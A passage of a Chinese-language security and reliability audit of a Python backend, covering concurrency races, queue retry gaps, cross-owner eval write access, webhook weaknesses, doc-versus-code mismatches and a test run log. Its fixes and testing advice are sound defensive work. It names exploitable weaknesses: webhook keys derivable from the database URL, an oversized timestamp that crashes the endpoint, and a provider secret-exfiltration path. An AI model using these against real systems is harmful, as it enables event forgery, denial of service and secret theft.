    save_run_refs(...)            # app/worker/attempt.py:1102
    start_attempt(...)            # app/worker/attempt.py:1117
    run_meta = {...}              # 之后离开事务、调用 Nova
```

- 触发路径：同线程连续追问（首个 ticket 仍 `queued` 时）→ `inbox_processor.py:431-466` 为每个 follow-up 都在 `ticket.stage == "queued"` 时调用 `_enqueue_run_attempt`；`tasks.enqueue_run_ticket_attempt` 的立即入队分支（`app/worker/tasks.py:347-364`）没有 `queueing_lock`（只有 `delay_seconds` 分支设置）。
- 两个 `run_ticket_attempt` 任务在 worker `WORKER_CONCURRENCY=2` 下并行：两个都通过 `_ticket_admission_context`（`ticket.stage=queued`、`assignment.status in (queued,running)`），都通过 `_run_ticket_attempt` 的 `assignment.status` 检查，各自生成 `run_id` 并调用 `save_run_refs` 覆盖；随后两个 Nova 同时运行。若两者都暂停，`create_requests_from_requirements`（`app/agent_runtime/hitl.py:131-215`）没有按 `requirement_id` 去重，会为同一暂停写两组 `requests`/`cards`。
- 建议：把「是否已有活动 run」做成数据库行锁内的 claim/fencing（如 assignment 增加 `lease_token/expires_at` 或 ticket mandate 的 `runtime.active_run_id` CAS），`running` 且 lease 有效时直接返回 `already_running`；resume 路径使用独立标记；立即入队同样加 per-ticket `queueing_lock`；`create_requests_from_requirements` 以 `(run_id, requirement_id)` 幂等；补并发追问/重复投递测试。

### F-17：非 `queued` 工单绕过并发准入（P2）

```python
# app/worker/attempt.py:916-917, 952-954
if stage != "queued" or cancel_requested_at is not None:
    return {"owner_token_hash": owner_hash, "runnable": False}
...
if context is None or not context["runnable"]:
    return _run_ticket_attempt(ticket_id_str, assignment_id_str)  # 不走 _WORKER_RUN_LIMITER
```

`working` 工单的重复投递/恢复路径直接执行 `_run_ticket_attempt`，不申请 `run:owner`/`run:global` 槽位；F-16 的重复运行同时会放大这种绕过。建议任何真正开始 run 的路径都先申请槽位（或只在确认 `waiting`/终态/无 assignment 时提前返回），并用同进程/DB lease 保证单次执行。

### F-18：`retry_card_action` 的 `inbox:` 分支无锁（P2）

```python
# app/worker/attempt.py:1440-1463
with session_scope() as session:
    event = session.get(InboxEvent, event_uuid)   # 无 lock_conversation/lock_project，无 FOR UPDATE
    if event is None or event.project_id != project_id:
        return "not_found"
    if event.status != "failed":
        return "idempotent"
    event.status = "received"
    ...
    ticket = existing_ticket_for_event(session, event)
    if ticket is not None and ticket.stage == "failed":
        ticket.stage = "queued"                  # 普通读改写；可与 cancel_ticket 竞争
```

与同级 `ticket:` 分支（`app/worker/attempt.py:1409-1416` 用 `_lock_scope` + `_reload_ticket`）不一致；并发 `cancel_ticket`（会话锁 → ticket `FOR UPDATE` → `stop_ticket` 置 `done/stopped`）与重试交错时，重试分支可能在取消提交后把 ticket 改回 `queued`，形成非法的 `done/stopped → queued` 迁移并丢失停止请求。建议复用 `_lock_scope` + `FOR UPDATE` 重读，并拒绝终态/已取消工单。

### F-02：Procrastinate 任务默认不重试 + 没有 stalled job 恢复（P1）

```python
# app/worker/tasks.py:91-92
@app.task(name="process_inbox", pass_context=True)
def process_inbox(context: JobContext, inbox_event_id: str) -> str: ...
# ... 109, 132, 150, 173, 223, 247, 265 行同样没有 retry 参数
# 只有：
@app.task(name="auto_name", pass_context=True, retry=0)  # line 283
```

虚环境中 `procrastinate/tasks.py:89` 的签名是 `retry: retry_module.RetryValue = False`；`procrastinate/worker.py:479-486` 启动时只做 `prune_stalled_workers()`，包内没有 `get_stalled_jobs()` 调用。因此：

- 任务抛异常 → `job.status = failed`，不会重新入队（除业务自身 scheduled retry，如 `run_ticket_attempt` 的并发拒绝延迟重投）。
- 任务执行中进程被 SIGKILL → job 停在 `doing`，不会有任何进程重新领取。
- 与文档声明冲突：`docs/engineering/idempotency.md:5`（「至少一次投递（Procrastinate）」）、`:134`（「Procrastinate 至少一次重试；任务重新执行时读 DB 当前状态」）、`docs/implementation/deploy.md:263`。

**受影响的直接路径**：`process_inbox`（异常时事件停在 received/processing，无 watchdog）；`asset_job`（见 F-04）；`build_version`（ticket 可能停在 working，1800s watchdog 后失败可重试）；`run_ticket_attempt`（assignment 停在 running，1800s watchdog 后失败）；`resume_requirement`（HITL 卡住有 watchdog 兜底，其他无）。建议：至少给幂等任务配置 `retry=RetryStrategy(max_attempts=..., wait=..., retry_filter=...)`（或 `RetryStrategy` 仅对瞬态异常），增加周期任务扫描 `get_stalled_jobs(timeout=...)` 并重新入队；同时把文档与实际行为对齐；增加「任务抛异常 / 模拟 doing 超时」测试。

### F-03：Milo 流式回复崩溃后永久 `processing`（P1）

```python
# app/worker/inbox_processor.py:965-987（节选）
reply, action = start_milo_reply(session, event=event, message=message, conversation=conversation)
if action == "skip":
    return True, None
```

```python
# app/domain/inbox.py:359-405（节选）
def start_milo_reply(...):
    ...
    if existing is not None:
        locked = session.scalar(select(Message).where(Message.id == existing.id).with_for_update()...)
        ...
        if current.status in ("completed", "processing"):
            return current, "skip"
```

`start_milo_reply` 在会话事务内创建 `Message(role="bot", agent_key="milo", status="processing")` 并提交；随后真正调用 LLM 流式生成。若进程在流式期间退出，重投（或重复投递）看到 `action == "skip"` 直接 `return True, None`，不会调用 `finalize_milo_reply`；`finalize_decision` 中 `_create_milo_reply`（`app/domain/inbox.py:544-545`）发现已有行直接 `return existing`，不修正状态。结果：

- bot 消息永停在 `status=processing`，没有 `message.updated(status=completed/failed)`，前端一直显示思考/流式中；
- `POST /api/cards/{id}/actions` 的 `retry` 目标 `inbox:<event_id>` 只有在 `event.status == "failed"` 时才重新入队（`app/worker/attempt.py:1446-1448`）；崩溃时事件可能是 `processing` 或 `processed`（若已走到 finalize），手工重试也返回 `idempotent`；
- watchdog 只处理 `requests`/`tickets`（`app/domain/watchdog.py`），不处理 inbox/messages 的 `processing`。

建议：给 streaming reply 增加「processing 超时/租约」；`start_milo_reply` 支持回收 stale processing 行（清空旧 delta 或基于 `updated_at` 重新生成）；watchdog 增加 `messages(status=processing)` 与 `inbox_events(status=processing)` 的收敛（失败卡 + 可重试）；补测试：预置 `processing` bot 回复与 `received` 事件，调用 process_inbox 应能恢复或清晰失败，而不是静默 `skip`。

### F-04：`asset_job` 崩溃后永久 `running`（P1）

```python
# app/worker/asset_jobs.py:144-166（节选）
job = session.scalar(select(AssetJob).where(AssetJob.id == job_uuid).with_for_update()...)
if job is None:
    return "not_found"
if job.status == "cancelled":
    return "cancelled"
if job.status != "queued":
    return "idempotent"
...
job.status = "running"
```

phase 1（本地短事务）提交 `running`/`processing` 后，在 phase 2（`_generate` + `_store_result` 写文件）期间崩溃/被 kill；重投进入 phase 1 看到 `status="running"` → `return "idempotent"`，永远不执行 phase 3；没有 watchdog/定时扫描 `asset_jobs`；`retry_asset`/`retry_job` API 只在失败状态下可用。建议：允许按 `started_at` 超时回收 `running` job（用租约/重试计数），或在 phase 3 失败路径覆盖；补 monkeypatch 崩溃恢复测试。

---

## 4. P2 / P3 细节与补充

### F-05 范围补充：Eval 全局 run 的跨 owner 写操作

- `get_eval_run_for_owner` 条件为 `or_(EvalRun.project_id.is_(None), Project.owner_token_hash == owner_token_hash)`（`app/domain/eval.py:233-250`）。
- 同样模式出现在 `list_eval_runs`（`:414-455`）、`eval_summary`（`:506-530`）、`list_eval_disagreements`（`:605-650`）、`get_disagreement_for_owner`（`:657-675`）。
- `create_eval_run` 允许 `project_id=None`（`app/domain/eval.py:341-410`；`app/api/schemas_eval.py:52`），并把当前 `owner_token_hash` 存进 run；但读取/取消不校验这个字段。
- 因此 Owner A 创建的 `project_id=null` 运行，Owner B 可以：
  - `GET /api/eval/runs` 列出（`app/api/eval.py:134-165`）；
  - `GET /api/eval/runs/{id}` 读取完整 `cases`（`:171-184`）；
  - `GET /api/eval/runs/{id}/report` 导出；
  - `POST /api/eval/runs/{id}/cancel` 取消（`:234-245` → `cancel_eval_run` `app/domain/eval.py:471-504`）；
  - `POST /api/eval/disagreements/{id}/resolve` 裁决其分歧（`:292-306` → `resolve_eval_disagreement` `:679-713`）。
- 口径冲突：`docs/engineering/identity-and-isolation.md:44` 说唯一全局例外是 CLI 创建的全局 run（`EVAL_CLI_OWNER_TOKEN_HASH`，`app/eval/service.py:35-36`）；`docs/api/08-eval-feedback.md:65` 又写「owner 只能看到全局评估（`project_id` 为空）与自己的项目评估」。代码按后者实现了「全局可读」，但顺手把「全局可写」也暴露了；测试 `tests/test_w2_06_api.py:522-576` 明确断言 Owner B 能看到 `global_run`，没有覆盖 B 取消/裁决。
- 建议：区分「全局可读」「全局可写」；取消/裁决仅允许 `owner_token_hash == EVAL_CLI_OWNER_TOKEN_HASH` 或 run 创建者；API 文档与隔离文档统一；测试矩阵增加跨 owner 取消/裁决 404。

### F-06 依赖成环竞态细节

`add_dependency`（`app/domain/issues.py:989-1037`）无任何锁；`_would_create_cycle`（`:534-560`）加载项目全部边做 DFS。两个并发事务分别加 `A→B`、`B→A` 时，各自读到旧边集、都判定无环，随后 `INSERT` 只受 `(issue_id, depends_on_issue_id)` 唯一约束保护（只能阻止重复边，不能阻止环）。修复：`lock_project(session, issue.project_id)`（项目中已有 advisory lock 约定和 `locks.py:lock_project`）后再检测与插入；或在同一事务内按 UUID 顺序 `SELECT ... FOR UPDATE` 两个 issue 行再检查。测试用两个独立 session 并发（`asyncio.gather`/线程）验证最多一个成功。

### F-07 Issue 状态机细节

```python
# app/domain/issues.py:895-905
if "status" in fields_set:
    new_status = _validate_status(data.get("status"))
    if new_status != issue.status:
        if new_status == "done":
            issue.completed_at = now
        elif issue.status == "done":
            issue.completed_at = None
        issue.status = new_status
        changed_fields.append("status")
```

`patch_issue` 只校验枚举，不校验迁移；`patch_issue_endpoint`（`app/api/issues.py:238-260`）直接写入。`milo_tools.update_issue`（`app/agent_runtime/milo_tools.py:1274-1356`）也调用同一个 `patch_issue`，把模型给出的 `status` 透传。文档 `docs/engineering/lifecycle-state-machines.md:153` 只记录 Milo 缺口，但「done 只由 owner 在 in_review 验收」的约束实际在服务端没有硬强制（owner API 从 `todo`/`in_progress` 也能直接 `done`）。建议在 `patch_issue` 加迁移校验（如 `done` 仅 `in_review → done`，`done` 仅允许显式 owner 操作；可引入 `allow_done` 内部参数给验收端点），并在 Milo 工具层拒绝 `status=done`。

### F-08 手动编辑与恢复锁序

- `restore_version`（`app/domain/versions.py:1042-1046`）先取 advisory：`lock_conversation` → `lock_project`，再 `_lock_conversation_row` → `_lock_project_row` → `_lock_version_row`。
- `evaluate_manual_edit_version` 落库（`app/worker/version_pipeline.py:1667-1692`）取 `Version FOR UPDATE` → `Project FOR UPDATE` → `Conversation FOR UPDATE`。
- 两条路径分别被 `POST /api/projects/{pid}/versions/{vid}/restore`（`app/api/versions.py`）与手动编辑 build（`PUT /api/versions/{vid}/files/{path}` 入队）触发；并发时形成资源环（conversation/project ↔ version），PostgreSQL 会中止一侧并返回 40P01，API 层未捕获 → 500。修复：统一获取全部 advisory 锁（conversation、project）后再按固定顺序行锁；或让 manual edit 落库也使用同一 `_lock_conversation_row/_lock_project_row/_lock_version_row` 顺序并先取 advisory。

### F-09 首页路由同步 LLM 的连接占用

`post_home_message`（`app/api/home.py:370-410`）在 `_resolve_home_target` 中调用 `_route_home_message`（`home.py:100-114`）→ `app/worker/home_router.py:61-84` 的 `runtime.start_run(...)`。在此之前同一个 `Session` 已经执行了 `_owner_projects`（`home.py:70-76`）、`_is_reusable_bootstrap_default`（`:78-97`）等查询，SQLAlchemy 自动开启事务并持有连接；`get_db` 只在请求结束时关闭会话。线程池为 AnyIO 默认 40（`app/core/db.py:40-48` 注释），连接池 20+20。因此路由调用（网络 I/O 可达数秒到模型超时）会占住一个线程和一个 DB 连接；并发量上来时 `pool_timeout=10` 会拖垮所有 API（不仅首页）。修复：把路由判定移到 Worker；或至少 `session.commit()`/关闭当前只读事务后再调用 LLM，加 `timeout`（如 3–5s）与并发限流（可用 `ConcurrencyLimiter`）；监控 `home_route` 调用耗时。

### F-10 主会话并发重复

`ensure_main_conversation`（`app/domain/conversations.py:155-210`）两次 `SELECT` 后再 `INSERT`；`post_home_message` 对每个新项目调用它（`app/api/home.py:179,219`）。两个并发首条消息都可能读不到会话并各自插入一条 `title="主聊天"` 的会话（没有唯一约束；模型层未见相关唯一索引）。同时 `_is_reusable_bootstrap_default`（`home.py:78-97`）的计数也是无锁读取，可能同时走「复用默认项目」与「新建项目」两条路径。建议用 `lock_project` 或 `lock_owner` 包住初始化，或对会话创建做 `ON CONFLICT`/唯一索引；补并发测试。

### F-19 ~ F-22（P3）细节索引

- **F-19**：`app/worker/inbox_processor.py:233-274`，队列排空后 `idempotent` 不退出循环，每条消息空转 50 次。
- **F-20**：`app/worker/inbox_processor.py:82-93`，`_EVENT_LOCKS.clear()` 可能清掉正在持有的锁。
- **F-21**：`app/domain/requests.py:197-198`，domain 层在抛 410 前 `session.commit()`，违反 caller-owns-transaction 约定。
- **F-22**：`app/domain/watchdog.py:354-385,399-400`，working/queued watchdog 分支忽略或清空 `cancel_requested_at`，把用户 STOP 变成 `failed` 或丢失。

> 补充新增条目（来自只读专项复核，已回读代码确认）：

- **F-23（P2）**：`app/domain/webhooks.py:50-60` 的 `WEBHOOK_SECRET_KEY` 未配置时回退到 `SHA256("super-atoms:webhook-master:" + DATABASE_URL)`；`deploy/k8s/configmap.yaml` 中未设置 `WEBHOOK_SECRET_KEY`，生产实际使用 DB URL 派生值。拿到 DB 连接串的人可推导所有 webhook 签名密钥并伪造入站事件；`docs/engineering/idempotency.md` §2.2 未披露该回退。建议生产强制配置主密钥（未配置时 fail-fast 或禁用 webhook），并把这个要求写进部署检查清单。
- **F-24（P3）**：`app/domain/webhooks.py:274-275` 在时间戳/HMAC 前先按 `endpoint.enabled` 返回 403（未知端点 404、签名错 401）；`app/api/middleware.py:126-131` 的端点限流在 body 读取前计数，未签名垃圾请求会占用真实发送方的 60 次/分桶。建议先验 HMAC 再判 enabled，并对失败签名单独限流。
- **F-25（P3）**：`app/api/session.py:38-85` 的 `bootstrap` 无 Origin 也可调用、每次不带 Cookie 都会新建 Owner+默认 Project+Policy+内置 Skills 快照（`ensure_owner_workspace`）；仅受 IP 桶 600 次/分限制，存在匿名 DB 膨胀与跨站会话重置风险。见 `app/api/middleware.py:39-41`（`ORIGIN_OPTIONAL_PATHS`）。
- **范围外观察（P3）**：`builder_sandbox` 的 `/internal/build-and-verify` 无共享密钥鉴权，唯一控制是 K8s NetworkPolicy（`app/worker/sandbox.py` 客户端未带认证头）；按任务范围不属于本次 `app/**` 正式 findings，但建议增加静态 token 作为纵深防御。

### F-11 文档 vs 实现（合同级差异）

| 文档声明 | 实现事实（证据） | 影响 |
|---|---|---|
| `docs/api/12:9`：资源 ID 是带前缀的 UUID（`prj_` / `i_` / `m_` / `v_` / `as_` 等；客户端不得解析前缀） | 所有序列化均输出裸 UUID：`app/domain/serialize.py:102`（`"id": str(project.id)`）、`message_dict` `:207`、`ticket_summary` `:387`；API 示例（docs/api/10）的 `c_...`/`t_...`/`m_...` 也与实际响应不符 | 客户端/集成按前缀写逻辑会失效；接口契约与文档脱节 |
| `docs/api/12:10`：服务端写入使用数据库时钟 | 后端普遍使用 Python `datetime.now(UTC)`：`app/domain/events.py:73-95`（`now_utc`）、`app/domain/messages.py:156`、`app/domain/issues.py:_now` 等；仅 `workspace.set_default_project` 使用了 `func.now()` 一处 | 多副本/容器时钟漂移会影响 token 日界线、watchdog 时间窗、幂等 TTL、调度器 DST 判断的一致性 |
| `docs/api/10:39`：`hello` 的 `replayed:false` | `app/api/events.py:84`：`"replayed": cursor is not None` | 客户端若按文档假设字段恒 false 会误判是否重放 |
| `docs/api/12:9-10` 与 `docs/engineering/identity-and-isolation.md:44` 对全局 Eval 口径 | 见 F-05：`docs/api/08:77` 与实现/测试允许任意 `project_id=null` 全局可见，隔离文档说仅 CLI owner 全局 | 修复 F-05 前需先统一口径并更新测试 |
| `docs/engineering/identity-and-isolation.md:30`：应用子域上的 owner API 返回 404 | `app/api/app_host.py:438-445` 对应用 Host 的 owner `/api/*` 返回 401 `unauthorized`（仅 `/health` 与 `/api/apps` 不匹配返回 404）；`tests/test_s1_06_host.py:330-331` 断言 401 | 文档与测试/实现矛盾，集成方会按 404 处理 |
| `docs/api/12` §2 错误码表未登记 `unauthorized` | `app/api/app_host.py:442` 实际返回 `code="unauthorized"`（401） | 违反「任何新错误码先在本表登记」的契约；前端按表处理会漏掉该分支 |
| `docs/api/05` §5 称 `POST /projects/{pid}/unpublish` 无需请求体、幂等 | `app/api/schemas.py:482-483` 定义 `UnpublishRequest(slug)`；`app/domain/publishing.py:382-396` 对不匹配 slug 返回 409 `slug_locked` | 按文档调用者可能遇到未文档化的 409 |
| `docs/api/09` §2 写 `invalid_key` 可能 400/422 | `app/domain/app_state.py:36-38` 始终返回 400 `invalid_key`（422 只用于 `validation_error` 等） | 文档与代码不一致（doc 12 的 400 是正确的） |
| `docs/engineering/idempotency.md` §7 引用 `tests/test_s1_02*` 作为验证证据 | 该文件已不存在（只剩 `tests/s1_02_helpers.py`）；实际覆盖在 `test_conversations_api.py`、`test_w7_quality_edges.py`、`test_w9_home_routing.py` | 审计证据链断点；`tests/contract/test_openapi.py:14-88` 与 `tests/test_static_frontend.py:62-160` 还维护同一份约 110 条路由清单，建议抽共享常量 |

> 建议优先修文档（成本低、风险小）；若团队坚持前缀/DB 时钟，应作为独立变更并补契约测试，不要在评审轮隐式改协议。
>
> 另：`docs/engineering/idempotency.md` §7 仍引用不存在的 `tests/test_s1_02*` 作为验证证据（实际覆盖在 `test_conversations_api.py`、`test_w7_quality_edges.py`、`test_w9_home_routing.py`），建议同步清理；`tests/contract/test_openapi.py:14-88` 与 `tests/test_static_frontend.py:62-160` 维护着同一份约 110 条路由清单，改动路由需双改，建议抽共享常量。

### F-12 Webhook 超长时间戳

```python
# app/domain/webhooks.py:285-292
raw_timestamp = timestamp_header.strip()
if not raw_timestamp.isdigit():
    raise AppError("webhook_timestamp_invalid", "Invalid webhook timestamp", status_code=401)
timestamp_seconds = int(raw_timestamp)
```

Python 3.13 默认 `int_max_str_digits=4300`；已实测 `int("9"*5000)` 抛 `ValueError: Exceeds the limit (4300 digits) for integer string conversion`。公共入口 `POST /api/webhooks/{id}` 在 HMAC 校验前直接 500，且产生异常日志。建议先校验 `len(raw_timestamp) <= 20`（或 `try/except ValueError`），统一返回 401；加测试。

### F-13 错误吞没（可诊断性）

`app/api/home.py:183-198` 对 `_route_home_message` 的 `Exception` 仅降级 `decision=None`，`app/worker/home_router.py:76-104` 又把 LLM/解析所有异常转为 `_fallback("new_project")`。结果是路由代码 bug、provider 配置错误、序列化错误都会用户侧表现为「又新建了一个项目」，且仅 `logger.warning`，API 响应与 SSE 无降级原因。建议：保留可降级的外部错误，但内部异常/配置错误要记录可观测字段（或返回明确错误/降级 card），避免掩盖问题。

### F-14 测试充分性（重点缺口）

> 补充（来自并发专项复核）：现有测试对以下路径覆盖良好——webhook HMAC/时间窗/64KB/项目锁去重、HITL 冲突回答与 resume claim 幂等、SSE replay/resync/heartbeat、publish 指针并发与回滚、host/cookie/namespace 隔离矩阵、共享 demo owner 的 owner 创建冲突安全、DST 调度。缺口集中在「暂停超时」「崩溃重投」「并发同一工单」与跨 owner 写权限。

现有测试覆盖面较广（安全矩阵、host/cookie、webhook、平台限流等），但以下关键不变量没有测试，导致本次 P0/P1/P2 均不在回归网内：

1. **Provider 密钥边界**：`tests/test_w2_05_providers.py:571-572` 直接用 `SYSTEM_LLM_API_KEY` + mock base_url 测试连接，未测试「owner 引用服务端密钥 + 外部 `base_url`」应被拒绝；也没有验证 `/providers/secret-refs` 在 owner scope 不暴露运维 secret 名。
2. **崩溃/重投恢复**：无 `asset_job` phase1 后崩溃、`_stream_milo_reply` 已有 processing bot 回复后重投、Procrastinate `doing`/异常重试的测试；`tests/test_pipeline_s1_04.py:1079` 固定了 `processing` 消息被 ignore 的语义，但没有覆盖「事件处理中崩溃→恢复」。
3. **并发不变量**：无并发 `add_dependency` 环检测、并发主会话创建、并发手动编辑/恢复锁序、并发同 key Idempotency-Key 不同 body（文档已知缺口）测试。
4. **跨 owner 写操作**：`tests/test_w2_06_api.py:522-576` 固定了非 CLI 全局 run 对 Owner B 可见；未断言 Owner B 不能取消/裁决。
5. **输入异常路径**：超长 webhook timestamp、超大 JSON body（应用层无统一 1MB 限制，仅依赖 ingress 限制，见 `docs/api/12` 校验表）没有负例测试。
6. **Watchdog HITL 超时**：`test_w7_quality_edges.py:560-680` 的 `awaiting_answer` 用例全部使用 `started_minutes_ago=5` 的 assignment，恰好避开了 F-15 的 30 分钟误杀；需要补旧 `started_at` 用例。
7. **测试可维护性**：`tests/test_platform_limits.py` 多处用 `_today_utc()` 做精确 `used` 断言，在 UTC 午夜滚动窗口可能 flaky（`test_day_rollover_resets_daily_budget` 已正确注入固定 `now`，可参照）；`test_import_boundaries.py:116` 名称/注释已过时；`insert_version`/`insert_asset` 在 4/2 个测试文件中重复定义（`tests/s1_02_helpers.py:213`、`tests/s1_06_helpers.py:68`、`tests/test_versions_s1_09.py:50`、`tests/test_w2_02_canvas.py:103`），建议收敛。

---

## 5. 验证与限制

### 实际运行

- `uv sync --frozen`：成功（本 worktree 的 `.venv` 已按 `uv.lock` 安装；后续命令可运行）。
- `uv run ruff check .`：**All checks passed!**，`real 0.26s / user 0.13s / sys 0.08s`。
- `uv run pytest -q`：**599 passed, 1 skipped**（`PIPESTATUS=0`），pytest 计时 `478.51s (0:07:58)`，`/usr/bin/time -p` wall `real 483.29s`（含本地临时 PostgreSQL 初始化与迁移）。
- 对照核验了 4 份只读专项复核（Worker 并发状态机、测试与冗余、安全隔离、文档对照）的输出；对新增 F-15~F-25 及文档差异逐条回读源码确认后写入。复核中同时确认了一批「已检查无问题」项：路径穿越防护（SPA static/app-host dist/AssetStore/sandbox）、SQL 注入（全 ORM/绑定参数）、Host 路由与 Cookie 隔离、webhook HMAC 顺序与 64KB 上限、CORS 缺失、SSE 认证/重放、连接器 OAuth state 绑定、日志脱敏、app_state 配额、限流阈值与文档一致、枚举 CHECK 约束与文档一致。重复 helper / 过时测试名 / 路由清单双维护 / `run_admission_lock` 预留未用等低优先级项不改变主结论。
- 最小 Python 复现：`int("9" * 5000)` 在 Python 3.13 抛 `ValueError: Exceeds the limit (4300 digits)`（支撑 F-12）；`[ '9'*5000 ].isdigit()` 为 `True`。
- 读取了 `deploy/k8s/configmap.yaml`、`web.yaml`、`worker.yaml` 核对线上配置（`DEMO_SHARED_OWNER=true`、`SYSTEM_LLM_ADAPTER=openai_like`、web/worker 各 1 副本）。
- 专项复核（只读 scout）覆盖了 Worker 并发/状态机、测试充分性、安全隔离、文档对照四个切片；输出中的 F-15~F-25 与文档差异结论均已回读源码逐条确认，未采信未经代码验证的推测项。

### 仅阅读推断（未实跑）

> 注：`tests/test_w7_quality_edges.py:560-680` 的 `awaiting_answer` 用例使用 5 分钟前的 assignment；按 F-15 的分析，将其 `started_minutes_ago` 改为 60 即可在现有 watchdog tick 中观察到误杀（本报告未修改测试，仅给出复现建议）；`run_watchdog_tick` 中 `_fail_timed_out_assignments` 在 `_fail_stale_awaiting_answer` 之前执行（`watchdog.py:424-450`）。

- F-01 的密钥外带链路基于静态阅读 `validate_*` → `create_owner_provider` → `probe_provider` → `test_connection` → `build_model` → `resolve_secret` 的完整调用链，未向真实/模拟可观测端点发起请求（遵守「不调用真实 LLM/外部服务」）；建议在单元测试中用 `httpx.MockTransport`/假 `model_builder` 验证。
- F-02 的 Procrastinate 行为基于安装版本 `procrastinate==3.12.0` 源码阅读（签名 `retry: RetryValue = False`、worker 仅 prune stalled workers、包内无 `get_stalled_jobs()` 调用；见 `.venv/lib/python3.13/site-packages/procrastinate/tasks.py:89`、`worker.py:479-486`）；未在真实 K8s SIGKILL 环境复验。
- F-23~F-25 的安全项基于配置/代码静态核对（`deploy/k8s/configmap.yaml` 未设置 `WEBHOOK_SECRET_KEY`、bootstrap 路径无 Origin 限制、webhook enabled 检查在 HMAC 之前），未对线上做探测。
- F-03/F-04 的崩溃路径为静态状态机推演；未跑崩溃注入测试。
- F-06/F-08/F-10 并发问题为锁/事务时序推演；未做并发压测。
- F-05 基于隔离文档、API 文档与测试三方口径对比；未执行跨 owner 取消请求（可由现有 `TestClient` 直接复现）。
- 性能相关（F-09/F-19）未做基准压测；仅做代码路径与资源占用静态分析。
- F-15/F-16/F-17/F-18/F-21/F-22 的状态机与锁序推演均基于当前代码逐行核对；未做真实并发压测，建议修复轮以两连接并发测试/崩溃注入测试固定。

### 范围外/未覆盖

- 未评审 `frontend/**`、`builder_sandbox/**`、`deploy/**` 的具体实现（仅读取配置用于风险判断；builder_sandbox 的安全观察见 §4 范围外说明）。
- 未覆盖真实 LLM / Composio / GitHub 网络调用、真实多副本并发、真实浏览器 OAuth/SSE。
- 本次没有修改 `app/`、`tests/`、`alembic/`、`docs/api/` 等任何既存文件；唯一新增文件为本报告。评审结论供后续修复轮分派，不包含修复代码。
- 评审时间盒约 75 分钟；测试基线运行覆盖全量（结果见 §1）。发现均按 `file:line` 给出，未对产品代码做任何修改或提交前的格式化。 
